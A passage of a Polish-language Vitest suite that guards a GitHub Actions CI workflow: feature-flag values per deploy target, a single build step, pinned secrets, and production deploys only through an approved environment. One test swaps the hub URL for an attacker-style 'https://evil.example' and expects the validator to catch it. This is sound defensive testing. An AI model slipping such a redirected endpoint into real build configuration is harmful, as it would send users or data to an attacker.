  it('PR na dev uruchamia CI', () => {
    const w = kopia();
    w.on.pull_request = { branches: ['main', 'dev'] };
    expect(naruszenia(w).join('|')).toMatch(/PR na dev/);
  });
  it('krok jakości z warunkiem (pomijany na dev)', () => {
    const w = kopia();
    w.jobs.ci.steps.find((k) => k.run === 'npm run lint')!.if = IF_PROD;
    expect(naruszenia(w).join('|')).toMatch(/krok lint ma warunek/);
  });
  it('usunięty krok testów', () => {
    const w = kopia();
    w.jobs.ci.steps = w.jobs.ci.steps.filter((k) => k.run !== 'npm run test -- --run');
    expect(naruszenia(w)).toContain('brak kroku testy');
  });
  it('przekazanie dist do wdrożenia przed krokiem build', () => {
    const w = kopia();
    const kroki = w.jobs.ci.steps;
    const [build] = kroki.splice(
      kroki.findIndex((k) => k.run === 'npm run build'),
      1,
    );
    kroki.push(build);
    expect(naruszenia(w).join('|')).toMatch(/wdrożenie przed krokiem build/);
  });
  it('trzecie wdrożenie bez ograniczeń', () => {
    const w = kopia();
    w.jobs.ci.steps.push({
      name: 'x',
      uses: 'cloudflare/wrangler-action@v4',
      with: { command: 'pages deploy dist' },
    });
    const b = naruszenia(w).join('|');
    expect(b).toMatch(/oczekiwano 2 wdrożeń/);
    expect(b).toMatch(/job ci wdraża \(bez środowiska\)/);
  });
  it('przełącznik usunięty z buildu', () => {
    const w = kopia();
    delete zmienneBuildu(w).VITE_MM_TESTIMONIALS;
    expect(naruszenia(w)).toContain('build bez VITE_MM_TESTIMONIALS');
  });
  it('przełącznik włączony tylko na produkcji (nie w Preview)', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_LIVE_PRICE_BAR =
      "${{ steps.target.outputs.target == 'prod' && '1' || '' }}";
    const b = naruszenia(w).join('|');
    expect(b).toMatch(/VITE_MM_LIVE_PRICE_BAR nie jest włączony w Preview/);
    expect(b).toMatch(/VITE_MM_LIVE_PRICE_BAR: zła wartość na produkcji/);
  });
  it('przełącznik włączony na stałe (także na produkcji)', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_LIVE_PRICE_BAR = '1';
    expect(naruszenia(w).join('|')).toMatch(/VITE_MM_LIVE_PRICE_BAR: zła wartość na produkcji/);
  });
  it.each(TYLKO_PREVIEW)('MIX-1838: %s (tylko Preview) włączony na produkcji = naruszenie', (f) => {
    const w = kopia();
    zmienneBuildu(w)[f] = '1';
    const b = naruszenia(w);
    expect(b).toContain(`${f}: zła wartość na produkcji ("1")`);
    expect(b).toContain(`${f}: zła wartość poza wdrożeniem ("1")`);
  });
  it('MIX-2054: VITE_MM_CUSTOMAPP_PSYCHON w ci.yml = „Preview 1, produkcja 1, PR pusty”', () => {
    const wyr = String(zmienneBuildu(wczytaj()).VITE_MM_CUSTOMAPP_PSYCHON);
    expect(wyr).toBe(WYRAZENIE_PREVIEW_I_PROD);
    expect(wartoscFlagi(wyr, 'preview')).toBe('1');
    expect(wartoscFlagi(wyr, 'prod')).toBe('1');
    expect(wartoscFlagi(wyr, 'none')).toBe('');
    expect([...WLACZONE_NA_PROD_BEZ_PR]).toEqual([
      'VITE_MM_CENNIK',
      'VITE_MM_CUSTOMAPP_PSYCHON',
      'VITE_MM_PROCESS_TIMELINE',
      ...WLACZONE_22_12,
    ]);
    expect(WLACZONE_NA_PROD.has('VITE_MM_CUSTOMAPP_PSYCHON')).toBe(false);
  });
  it('MIX-2054: przywrócone wyrażenie tylko-Preview dla PsychON (produkcja pusta) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CUSTOMAPP_PSYCHON = WYRAZENIE_PREVIEW;
    expect(naruszenia(w)).toEqual(['VITE_MM_CUSTOMAPP_PSYCHON: zła wartość na produkcji ("")']);
  });
  it('MIX-2054: PsychON jako stała 1 (włączony też w PR) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CUSTOMAPP_PSYCHON = '1';
    expect(naruszenia(w)).toEqual(['VITE_MM_CUSTOMAPP_PSYCHON: zła wartość poza wdrożeniem ("1")']);
  });
  it('MIX-2054: PsychON tylko na produkcji (bez Preview) albo z PR zamiast produkcji = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CUSTOMAPP_PSYCHON =
      "${{ steps.target.outputs.target == 'prod' && '1' || '' }}";
    expect(naruszenia(w)).toEqual(['VITE_MM_CUSTOMAPP_PSYCHON nie jest włączony w Preview']);
    const w2 = kopia();
    zmienneBuildu(w2).VITE_MM_CUSTOMAPP_PSYCHON = WYRAZENIE_PREVIEW_I_PROD.replace(
      "'prod'",
      "'none'",
    );
    const b = naruszenia(w2);
    expect(b).toContain('VITE_MM_CUSTOMAPP_PSYCHON: zła wartość na produkcji ("")');
    expect(b).toContain('VITE_MM_CUSTOMAPP_PSYCHON: zła wartość poza wdrożeniem ("1")');
  });
  it('MIX-2054: wyrażenie dwóch celów w innej postaci (spacje, != , trzy cele) = nieznana postać (fail-closed)', () => {
    for (const wyr of [
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod')  && '1' || '' }}",
      "${{ steps.target.outputs.target != 'none' && '1' || '' }}",
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod' || steps.target.outputs.target == 'none') && '1' || '' }}",
      "${{ (steps.target.outputs.target == 'preview' || github.ref == 'refs/heads/main') && '1' || '' }}",
    ]) {
      const w = kopia();
      zmienneBuildu(w).VITE_MM_CUSTOMAPP_PSYCHON = wyr;
      expect(naruszenia(w).join('|')).toMatch(
        /VITE_MM_CUSTOMAPP_PSYCHON: nieznana postać wyrażenia/,
      );
    }
  });
  it('MIX-2054: wyrażenie dwóch celów dla przełącznika wyceny (włącza produkcję) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_LIVE_PRICE_BAR = WYRAZENIE_PREVIEW_I_PROD;
    expect(naruszenia(w)).toEqual(['VITE_MM_LIVE_PRICE_BAR: zła wartość na produkcji ("1")']);
  });
  it('MIX-2077: przywrócone wyrażenie tylko-Preview dla /cennik/ (produkcja pusta) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CENNIK = WYRAZENIE_PREVIEW;
    expect(naruszenia(w)).toEqual(['VITE_MM_CENNIK: zła wartość na produkcji ("")']);
  });
  it('MIX-2077: /cennik/ jako stała 1 (włączony też w PR) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CENNIK = '1';
    expect(naruszenia(w)).toEqual(['VITE_MM_CENNIK: zła wartość poza wdrożeniem ("1")']);
  });
  it('MIX-2077: /cennik/ tylko na produkcji (bez Preview) albo z PR zamiast produkcji = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_CENNIK = "${{ steps.target.outputs.target == 'prod' && '1' || '' }}";
    expect(naruszenia(w)).toEqual(['VITE_MM_CENNIK nie jest włączony w Preview']);
    const w2 = kopia();
    zmienneBuildu(w2).VITE_MM_CENNIK = WYRAZENIE_PREVIEW_I_PROD.replace("'prod'", "'none'");
    const b = naruszenia(w2);
    expect(b).toContain('VITE_MM_CENNIK: zła wartość na produkcji ("")');
    expect(b).toContain('VITE_MM_CENNIK: zła wartość poza wdrożeniem ("1")');
  });
  it('MIX-2077: wyrażenie dwóch celów w innej postaci (spacje, !=, trzy cele, inny warunek) = nieznana postać (fail-closed)', () => {
    for (const wyr of [
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod')  && '1' || '' }}",
      "${{ steps.target.outputs.target != 'none' && '1' || '' }}",
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod' || steps.target.outputs.target == 'none') && '1' || '' }}",
      "${{ (steps.target.outputs.target == 'preview' || github.ref == 'refs/heads/main') && '1' || '' }}",
    ]) {
      const w = kopia();
      zmienneBuildu(w).VITE_MM_CENNIK = wyr;
      expect(naruszenia(w).join('|')).toMatch(/VITE_MM_CENNIK: nieznana postać wyrażenia/);
    }
  });
  it('MIX-2077: wyrażenie dwóch celów dla innego przełącznika (wycena, czat) = naruszenie', () => {
    for (const f of ['VITE_MM_LIVE_PRICE_BAR', 'VITE_MM_ASYSTENT']) {
      const w = kopia();
      zmienneBuildu(w)[f] = WYRAZENIE_PREVIEW_I_PROD;
      expect(naruszenia(w)).toEqual([`${f}: zła wartość na produkcji ("1")`]);
    }
  });
  it('MIX-1317: VITE_MM_PROCESS_TIMELINE w ci.yml = „Preview 1, produkcja 1, PR pusty”', () => {
    const zmienne = zmienneBuildu(wczytaj());
    const wyr = String(zmienne.VITE_MM_PROCESS_TIMELINE);
    expect(wyr).toBe(WYRAZENIE_PREVIEW_I_PROD);
    expect(wyr).toBe(zmienne.VITE_MM_HERO_PRICE);
    expect(wartoscFlagi(wyr, 'preview')).toBe('1');
    expect(wartoscFlagi(wyr, 'prod')).toBe('1');
    expect(wartoscFlagi(wyr, 'none')).toBe('');
    expect(przelacznikiZKodu()).toContain('VITE_MM_PROCESS_TIMELINE');
    expect(WLACZONE_NA_PROD.has('VITE_MM_PROCESS_TIMELINE')).toBe(false);
    expect(WLACZONE_NA_PROD_BEZ_PR.has('VITE_MM_PROCESS_TIMELINE')).toBe(true);
  });
  it.each<[string, string, string[]]>([
    ['stała 1 (włączona też w PR)', '1', [': zła wartość poza wdrożeniem ("1")']],
    ['bez celu prod', WYRAZENIE_PREVIEW, [': zła wartość na produkcji ("")']],
    [
      'bez celu preview',
      "${{ steps.target.outputs.target == 'prod' && '1' || '' }}",
      [' nie jest włączony w Preview'],
    ],
    [
      'z celem none zamiast prod',
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'none') && '1' || '' }}",
      [': zła wartość na produkcji ("")', ': zła wartość poza wdrożeniem ("1")'],
    ],
    [
      'z trzecim celem none',
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod' || steps.target.outputs.target == 'none') && '1' || '' }}",
      [': nieznana postać wyrażenia'],
    ],
    [
      'z zamienionymi wartościami',
      "${{ (steps.target.outputs.target == 'preview' || steps.target.outputs.target == 'prod') && '' || '1' }}",
      [': nieznana postać wyrażenia'],
    ],
  ])('MIX-1317: oś procesu %s = naruszenie', (_opis, wyrazenie, oczekiwane) => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_PROCESS_TIMELINE = wyrazenie;
    const b = naruszenia(w);
    expect(b).toHaveLength(oczekiwane.length);
    oczekiwane.forEach((o, i) => expect(b[i]).toContain(`VITE_MM_PROCESS_TIMELINE${o}`));
  });
  it('MIX-1317: oś procesu usunięta z buildu albo z literówką w nazwie = naruszenie', () => {
    const w = kopia();
    delete zmienneBuildu(w).VITE_MM_PROCESS_TIMELINE;
    expect(naruszenia(w)).toContain('build bez VITE_MM_PROCESS_TIMELINE');
    const w2 = kopia();
    const zmienne = zmienneBuildu(w2);
    zmienne.VITE_MM_PROCES_TIMELINE = zmienne.VITE_MM_PROCESS_TIMELINE;
    delete zmienne.VITE_MM_PROCESS_TIMELINE;
    expect(naruszenia(w2)).toContain('build bez VITE_MM_PROCESS_TIMELINE');
    expect(naruszenia(w2)).toContain('build: nieznany klucz VITE_MM_PROCES_TIMELINE');
  });
  it('MIX-1317: drugi wpis przełącznika osi w innym kroku = naruszenie', () => {
    const w = kopia();
    w.jobs.ci.steps.push({ run: 'true', env: { VITE_MM_PROCESS_TIMELINE: '1' } });
    expect(naruszenia(w).join('|')).toContain('VITE_MM_* poza krokiem budowy');
  });
  it('MIX-2077: VITE_MM_CENNIK w ci.yml = „Preview 1, produkcja 1, PR pusty”', () => {
    const w = wczytaj();
    const wyr = String(zmienneBuildu(w).VITE_MM_CENNIK);
    expect(wyr).toBe(WYRAZENIE_PREVIEW_I_PROD);
    expect(wartoscFlagi(wyr, 'preview')).toBe('1');
    expect(wartoscFlagi(wyr, 'prod')).toBe('1');
    expect(wartoscFlagi(wyr, 'none')).toBe('');
    expect(przelacznikiZKodu()).toContain('VITE_MM_CENNIK');
    expect([...WLACZONE_NA_PROD_BEZ_PR]).toEqual([
      'VITE_MM_CENNIK',
      'VITE_MM_CUSTOMAPP_PSYCHON',
      'VITE_MM_PROCESS_TIMELINE',
      ...WLACZONE_22_12,
    ]);
    expect(WLACZONE_NA_PROD.has('VITE_MM_CENNIK')).toBe(false);
  });
  it('MIX-1855: VITE_MM_CENNIK usunięty z buildu = naruszenie; wyłączony w Preview = naruszenie', () => {
    const w = kopia();
    delete zmienneBuildu(w).VITE_MM_CENNIK;
    expect(naruszenia(w)).toContain('build bez VITE_MM_CENNIK');
    const w2 = kopia();
    zmienneBuildu(w2).VITE_MM_CENNIK = '';
    expect(naruszenia(w2).join('|')).toMatch(/VITE_MM_CENNIK: nieznana postać wyrażenia/);
  });
  it('MIX-1838/1856/1896/2054/2077: poza WLACZONE_NA_PROD, /cennik/ (MIX-2077) i PsychON (MIX-2054) i osi procesu (MIX-4608) zostają dokładnie audyt na żywo, czat i konfigurator wyceny', () => {
    const inne = przelacznikiZKodu().filter(
      (x) => !WLACZONE_NA_PROD.has(x) && !WLACZONE_NA_PROD_BEZ_PR.has(x),
    );
    expect(inne).toEqual(WYLACZONE_NA_PROD);
    const zmienne = zmienneBuildu(wczytaj());
    for (const f of WYLACZONE_NA_PROD) expect(zmienne[f]).toBe(WYRAZENIE_PREVIEW);
  });
  it('MIX-2532: VITE_MM_AUDYT_PLACES jest w kodzie, ale nie ma go w buildzie (wyłączony wszędzie, także Preview)', () => {
    expect([...WYLACZONE_WSZEDZIE]).toEqual(['VITE_MM_AUDYT_PLACES']);
    expect(wszystkieZKodu()).toContain('VITE_MM_AUDYT_PLACES');
    expect(przelacznikiZKodu()).not.toContain('VITE_MM_AUDYT_PLACES');
    const w = wczytaj();
    expect(zmienneBuildu(w).VITE_MM_AUDYT_PLACES).toBeUndefined();
    expect(fs.readFileSync(plik, 'utf8')).not.toContain('VITE_MM_AUDYT_PLACES');
    expect(naruszenia(w)).toEqual([]);
  });
  it('MIX-2532: VITE_MM_AUDYT_PLACES dopisany do buildu (np. włączony w Preview) = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_AUDYT_PLACES = WYRAZENIE_PREVIEW;
    expect(naruszenia(w)).toContain('build: nieznany klucz VITE_MM_AUDYT_PLACES');
  });
  it.each([...WLACZONE_NA_PROD].sort())(
    'MIX-1838: %s zdjęty z produkcji (wyrażenie tylko-Preview) = naruszenie',
    (f) => {
      const w = kopia();
      zmienneBuildu(w)[f] = WYRAZENIE_PREVIEW;
      const b = naruszenia(w);
      expect(b).toContain(`${f}: zła wartość na produkcji ("")`);
      expect(b).toContain(`${f}: zła wartość poza wdrożeniem ("")`);
    },
  );
  it('każdy przełącznik spoza WLACZONE_NA_PROD włączony na stałe jest wykrywany', () => {
    // /cennik/ (MIX-2077) i PsychON (MIX-2054) mają '1' na produkcji; ich stałą 1 łapią testy „włączony też w PR”.
    const inne = przelacznikiZKodu().filter(
      (x) => !WLACZONE_NA_PROD.has(x) && !WLACZONE_NA_PROD_BEZ_PR.has(x),
    );
    expect(inne.length).toBeGreaterThanOrEqual(3);
    for (const f of inne) {
      const w = kopia();
      zmienneBuildu(w)[f] = '1';
      expect(naruszenia(w).join('|')).toContain(`${f}: zła wartość na produkcji`);
    }
  });
  it('na produkcji włączone są dokładnie MOBILE_MENU_B, VIEW_TRANSITIONS, pięć z MIX-1838 i PORTFOLIO_VIDEO (MIX-1896)', () => {
    expect([...WLACZONE_NA_PROD].sort()).toEqual([
      'VITE_MM_AI_SECTION',
      'VITE_MM_COOKIE_BANNER_STATIC',
      'VITE_MM_MOBILE_MENU_B',
      'VITE_MM_PORTFOLIO_VIDEO',
      'VITE_MM_POWIAZANE',
      'VITE_MM_RZESZOW_SEKCJE',
      'VITE_MM_TESTIMONIALS',
      'VITE_MM_VIEW_TRANSITIONS',
    ]);
  });
  it('MIX-1838/MIX-1896: prawdziwy ci.yml ma osiem przełączników produkcji jako stałe 1', () => {
    expect(WLACZONE_NA_PROD.size).toBe(8);
    const zmienne = zmienneBuildu(wczytaj());
    for (const f of WLACZONE_NA_PROD) expect(zmienne[f]).toBe('1');
  });
  it('MIX-1896: VITE_MM_PORTFOLIO_VIDEO w prawdziwym ci.yml to stała 1 (Preview, produkcja i PR)', () => {
    const wyr = String(zmienneBuildu(wczytaj()).VITE_MM_PORTFOLIO_VIDEO);
    expect(wyr).toBe('1');
    for (const cel of ['preview', 'prod', 'none'] as const)
      expect(wartoscFlagi(wyr, cel)).toBe('1');
  });
  it('MIX-1896: przywrócone wyrażenie tylko-Preview dla filmów portfolio = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_PORTFOLIO_VIDEO = WYRAZENIE_PREVIEW;
    const b = naruszenia(w);
    expect(b).toContain('VITE_MM_PORTFOLIO_VIDEO: zła wartość na produkcji ("")');
    expect(b).toContain('VITE_MM_PORTFOLIO_VIDEO: zła wartość poza wdrożeniem ("")');
  });
  it('VIEW_TRANSITIONS wyłączone na produkcji (MIX-1833 zdjęte)', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_VIEW_TRANSITIONS =
      "${{ steps.target.outputs.target == 'preview' && '1' || '' }}";
    expect(naruszenia(w).join('|')).toMatch(/VITE_MM_VIEW_TRANSITIONS: zła wartość na produkcji/);
  });
  it('przełącznik z nieznanym wyrażeniem (fail-closed)', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_TESTIMONIALS = "${{ github.ref == 'refs/heads/dev' && '1' || '' }}";
    expect(naruszenia(w).join('|')).toMatch(/VITE_MM_TESTIMONIALS: nieznana postać wyrażenia/);
  });
  it('MOBILE_MENU_B wyłączone na produkcji (MIX-1465 zdjęte)', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_MOBILE_MENU_B =
      "${{ steps.target.outputs.target == 'preview' && '1' || '' }}";
    expect(naruszenia(w).join('|')).toMatch(/VITE_MM_MOBILE_MENU_B: zła wartość na produkcji/);
  });
});

// MIX-1846 (uwagi a i b weryfikatora MIX-1838): formy A10 (inna postać PREONBOARD_KEY), O3 (dodatkowy
// krok budowy z przełącznikiem wyceny), M2 (parser wartości przyjmujący nie-'1'). Każda odmowa ma
// dozwolonego bliźniaka.
describe('MIX-1846: zasięg przełączników — wszystkie kroki, zadania i workflow (allowlista)', () => {
  const WYCENA = 'VITE_MM_LIVE_PRICE_BAR';

  it('prawdziwy ci.yml: zero naruszeń zasięgu, PREONBOARD i HUB_URL w przypiętej postaci', () => {
    const w = wczytaj();
    expect(naruszeniaZasiegu(w)).toEqual([]);
    for (const [k, v] of Object.entries(PRZYPIETE)) expect(zmienneBuildu(w)[k]).toBe(v);
  });

  it.each(WYCENA_WYLACZONA_NA_PROD)(
    'O3: dodatkowy krok `npm run build` po buildzie z %s=1 = naruszenie',
    (f) => {
      const w = kopia();
      wstawPoBuildzie(w, { name: 'Build 2', run: 'npm run build', env: { [f]: '1' } });
      const b = naruszenia(w);
      expect(b).toContain('krok „Build 2”: VITE_MM_* poza krokiem budowy');
      expect(b).toContain('krok „Build 2”: budowa poza krokiem budowy');
    },
  );

  it('O3: dodatkowy krok `npx vite build` z przełącznikiem w wyrażeniu prod = naruszenie', () => {
    const w = kopia();
    wstawPoBuildzie(w, {
      name: 'Rebuild',
      run: 'npx vite build',
      env: { [WYCENA]: "${{ steps.target.outputs.target == 'prod' && '1' || '' }}" },
    });
    const b = naruszenia(w);
    expect(b).toContain('krok „Rebuild”: VITE_MM_* poza krokiem budowy');
    expect(b).toContain('krok „Rebuild”: budowa poza krokiem budowy');
  });

  it('O3: przełącznik w `run:` innego kroku (bez env) = naruszenie', () => {
    const w = kopia();
    wstawPoBuildzie(w, { name: 'Full', run: `${WYCENA}=1 npm run build:full` });
    const b = naruszenia(w);
    expect(b).toContain('krok „Full”: VITE_MM_* poza krokiem budowy');
    expect(b).toContain('krok „Full”: budowa poza krokiem budowy');
  });

  it('O3: dodatkowy krok budowy BEZ przełączników też jest odmową (jedno miejsce budowy)', () => {
    const w = kopia();
    wstawPoBuildzie(w, { name: 'Build bez flag', run: 'npm run build' });
    expect(naruszenia(w)).toEqual(['krok „Build bez flag”: budowa poza krokiem budowy']);
  });

  it('O3: zapis przełącznika do $GITHUB_ENV przed buildem = naruszenie (także rozbity napis)', () => {
    const w = kopia();
    wstawPrzedBuildem(w, { name: 'Env', run: `echo "${WYCENA}=1" >> "$GITHUB_ENV"` });
    let b = naruszenia(w);
    expect(b).toContain('krok „Env”: VITE_MM_* poza krokiem budowy');
    expect(b).toContain('krok „Env”: zapis do $GITHUB_ENV');
    const w2 = kopia();
    wstawPrzedBuildem(w2, {
      name: 'Env2',
      run: 'echo "VITE_""MM_LIVE_PRICE_BAR=1" >> $GITHUB_ENV',
    });
    b = naruszenia(w2);
    expect(b).toEqual(['krok „Env2”: zapis do $GITHUB_ENV']);
  });

  it('O3: przełącznik w env zadania ci = naruszenie', () => {
    const w = kopia();
    w.jobs.ci.env = { [WYCENA]: '1' };
    expect(naruszenia(w)).toEqual(['zadanie „ci”: VITE_MM_* poza krokiem budowy']);
  });

  it('O3: przełącznik w env całego workflow = naruszenie', () => {
    const w = kopia();
    w.env = { ...w.env, [WYCENA]: '1' };
    expect(naruszenia(w)).toEqual(['workflow: VITE_MM_* poza krokiem budowy']);
  });

  it('O3: drugie zadanie budujące z przełącznikiem = naruszenie (sprawdzane wszystkie zadania)', () => {
    const w = kopia();
    w.jobs.drugie = {
      'runs-on': 'ubuntu-latest',
      steps: [{ name: 'Build prod', run: 'npm run build', env: { [WYCENA]: '1' } }],
    };
    const b = naruszenia(w);
    expect(b).toContain('krok „Build prod”: VITE_MM_* poza krokiem budowy');
    expect(b).toContain('krok „Build prod”: budowa poza krokiem budowy');
  });

  it('małe litery w kluczu (vite_mm_) też są łapane', () => {
    const w = kopia();
    wstawPoBuildzie(w, { name: 'X', run: 'npm run audit:x', env: { vite_mm_live_price_bar: '1' } });
    expect(naruszenia(w)).toEqual(['krok „X”: VITE_MM_* poza krokiem budowy']);
  });

  it('nieznany klucz VITE_MM_* w buildzie = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_NOWA_WYCENA = '1';
    expect(naruszenia(w)).toEqual(['build: nieznany klucz VITE_MM_NOWA_WYCENA']);
  });

  it('przełącznik w `with:` kroku budowy (poza env) = naruszenie', () => {
    const w = kopia();
    krokBuild(w).with = { args: `${WYCENA}=1` };
    expect(naruszenia(w)).toEqual([
      'krok „🏗️ Build, Sitemap, Prerender, Size-check”: VITE_MM_* poza env kroku budowy',
    ]);
  });

  it('bliźniaki dozwolone: krok audytu z innym env, env zadania bez VITE_MM_*, zapis do GITHUB_OUTPUT', () => {
    const w = kopia();
    wstawPoBuildzie(w, { name: 'Audyt', run: 'npm run audit:x', env: { NODE_OPTIONS: '--x' } });
    wstawPrzedBuildem(w, { name: 'Out', id: 'o', run: 'echo "a=1" >> "$GITHUB_OUTPUT"' });
    w.jobs.ci.env = { FORCE_COLOR: '1' };
    w.env = { ...w.env, CI_X: '1' };
    expect(naruszenia(w)).toEqual([]);
  });

  it.each<[string, string[]]>([
    ['1', []],
    ['abc', []],
    ['${{ vars.VITE_MM_PREONBOARD_KEY }}', []],
    // MIX-1976 r2: sekret spoza allowlisty joba ci jest też naruszeniem reguły sekretów.
    [
      '${{ secrets.VITE_MM_PREONBOARD_KEY_TEST }}',
      ['job „ci”: sekret VITE_MM_PREONBOARD_KEY_TEST spoza listy'],
    ],
    ["${{ secrets.VITE_MM_PREONBOARD_KEY || 'x' }}", []],
    [' ${{ secrets.VITE_MM_PREONBOARD_KEY }}', []],
    ['', []],
  ])('A10: VITE_MM_PREONBOARD_KEY w postaci %j = naruszenie', (v, dodatkowe) => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_PREONBOARD_KEY = v;
    expect(naruszenia(w)).toEqual([
      ...dodatkowe,
      'VITE_MM_PREONBOARD_KEY: zmieniona postać (przypięta do sekretu/zmiennej)',
    ]);
  });

  it('A10: VITE_MM_PREONBOARD_KEY usunięty z buildu = naruszenie', () => {
    const w = kopia();
    delete zmienneBuildu(w).VITE_MM_PREONBOARD_KEY;
    expect(naruszenia(w)).toEqual([
      'VITE_MM_PREONBOARD_KEY: zmieniona postać (przypięta do sekretu/zmiennej)',
    ]);
  });

  it('A10: VITE_MM_HUB_URL podmieniony = naruszenie', () => {
    const w = kopia();
    zmienneBuildu(w).VITE_MM_HUB_URL = 'https://evil.example';
    expect(naruszenia(w)).toEqual([
      'VITE_MM_HUB_URL: zmieniona postać (przypięta do sekretu/zmiennej)',
    ]);
  });
});

describe('MIX-1846: wartoscFlagi włącza wyłącznie dokładnie "1" (M2)', () => {
  it('"1" i wyrażenie tylko-dla-celu są przyjmowane (bliźniaki)', () => {
    expect(wartoscFlagi('1', 'prod')).toBe('1');
    expect(wartoscFlagi(WYRAZENIE_PREVIEW, 'preview')).toBe('1');
    expect(wartoscFlagi(WYRAZENIE_PREVIEW, 'prod')).toBe('');
  });

  it.each([
    ['true'],
    [' 1'],
    ['1 '],
    ['yes'],
    ['TRUE'],
    ['  '],
    [' \t'],
    [''],
    ['01'],
    [true],
    [1],
    [null],
  ])('wartość %j = nieznana postać (błąd)', (v) => {
    expect(() => wartoscFlagi(v, 'prod')).toThrow(/nieznana postać wyrażenia flagi/);
  });

  it.each([['true'], [' 1'], ['yes'], ['  ']])(
    'przełącznik wyceny z wartością %j w ci.yml = naruszenie (nie jest brany za włączony ani wyłączony)',
    (v) => {
      const w = kopia();
      zmienneBuildu(w).VITE_MM_LIVE_PRICE_BAR = v;
      expect(naruszenia(w)).toEqual([
        `VITE_MM_LIVE_PRICE_BAR: nieznana postać wyrażenia flagi: ${JSON.stringify(v)}`,
      ]);
    },
  );

  it('przełącznik produkcji jako bool true z YAML (bez cudzysłowu) = naruszenie', () => {
    const w = kopia();
    (zmienneBuildu(w) as Record<string, unknown>).VITE_MM_TESTIMONIALS = true;
    expect(naruszenia(w).join('|')).toMatch(
      /VITE_MM_TESTIMONIALS: nieznana postać wyrażenia flagi: true \(nie napis\)/,
    );
  });
});

describe('MIX-1846: package.json nie ustawia przełączników poza ci.yml', () => {
  it('żaden skrypt npm nie zawiera VITE_MM_*', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8')) as {
      scripts: Record<string, string>;
    };
    expect(Object.keys(pkg.scripts).length).toBeGreaterThan(5);
    for (const [n, s] of Object.entries(pkg.scripts))
      expect(`${n}: ${s}`).not.toMatch(WZOR_VITE_MM);
  });
});

// MIX-1976: wdrożenie produkcji tylko po akceptacji (środowisko GitHub `production`).
// Kryterium 1: job produkcji ma `environment: production`; job ci (PR, main, dev) nie ma środowiska;
// Preview wdraża job deploy-preview ze środowiskiem `preview` (r2: token w sekrecie środowiska).
// Każda negatywna noga ma bliźniaka: prawdziwy plik (pierwszy test) przechodzi bez naruszeń.
describe('ci.yml: MIX-1976 produkcja tylko przez środowisko production', () => {
  it('prawdziwy plik: deploy-prod ze środowiskiem production, po ci, tylko na celu prod', () => {
    const w = wczytaj();
    expect(Object.keys(w.jobs).sort()).toEqual(['ci', JOB_PREVIEW, JOB_PROD, JOB_SMOKE]);
    expect(w.jobs[JOB_PROD].environment).toBe('production');
    expect(w.jobs[JOB_PROD].needs).toBe('ci');
    expect(w.jobs[JOB_PROD].if).toBe(IF_JOB_PROD);
    expect(w.jobs.ci.outputs?.target).toBe(OUTPUT_TARGET);
    expect(naruszeniaProd(w)).toEqual([]);
  });
  it('PR i main w jobie ci bez środowiska; Preview w deploy-preview ze środowiskiem preview', () => {
    const w = wczytaj();
    expect(w.jobs.ci.environment).toBeUndefined();
    expect(w.jobs[JOB_PREVIEW].environment).toBe('preview');
    expect(krokiPreview(w)).toContain(wdrozenieDev(w));
    expect(w.jobs.ci.steps.some((k) => k.run === RUN_GUARD)).toBe(false);
    expect(wdrozenia(w).filter((k) => w.jobs.ci.steps.includes(k))).toHaveLength(0);
    expect(naruszeniaPreview(w)).toEqual([]);
  });
  it('PR i workflow_dispatch na main dają cel none, więc job produkcji się nie uruchamia', () => {
    // Cel liczy ci-deploy-guard.sh (testy: ciDeployGuard.test.ts); tu: job produkcji zależy WYŁĄCZNIE od niego.
    const w = wczytaj();
    expect(w.jobs[JOB_PROD].if).not.toMatch(/github\./);
    expect(JSON.stringify(w.on.pull_request)).not.toMatch(/target/);
  });

  const zmien = (f: (w: Workflow) => void) => {
    const w = kopia();
    f(w);
    return naruszenia(w);
  };
  it.each<[string, (w: Workflow) => void, string]>([
    [
      'bez environment',
      (w) => delete w.jobs[JOB_PROD].environment,
      'job produkcji bez środowiska production',
    ],
    [
      'environment staging',
      (w) => (w.jobs[JOB_PROD].environment = 'staging'),
      'job produkcji bez środowiska production',
    ],
    [
      'environment z wyrażeniem',
      (w) => (w.jobs[JOB_PROD].environment = "${{ 'production' }}"),
      'job produkcji bez środowiska production',
    ],
    [
      'environment jako pusta nazwa',
      (w) => (w.jobs[JOB_PROD].environment = ''),
      'job produkcji bez środowiska production',
    ],
    [
      '(e) environment production w jobie ci (PR i main dostałyby sekret środowiska)',
      (w) => (w.jobs.ci.environment = 'production'),
      'job „ci” ma środowisko (PR i main biegną w nim bez akceptacji)',
    ],
    [
      '(e) environment preview w jobie ci',
      (w) => (w.jobs.ci.environment = 'preview'),
      'job „ci” ma środowisko (PR i main biegną w nim bez akceptacji)',
    ],
    [
      'job produkcji bez needs',
      (w) => delete w.jobs[JOB_PROD].needs,
      'job produkcji nie czeka na ci',
    ],
    [
      'job produkcji bez warunku',
      (w) => delete w.jobs[JOB_PROD].if,
      'job produkcji nie wymaga target=prod',
    ],
    [
      'job produkcji z warunkiem always()',
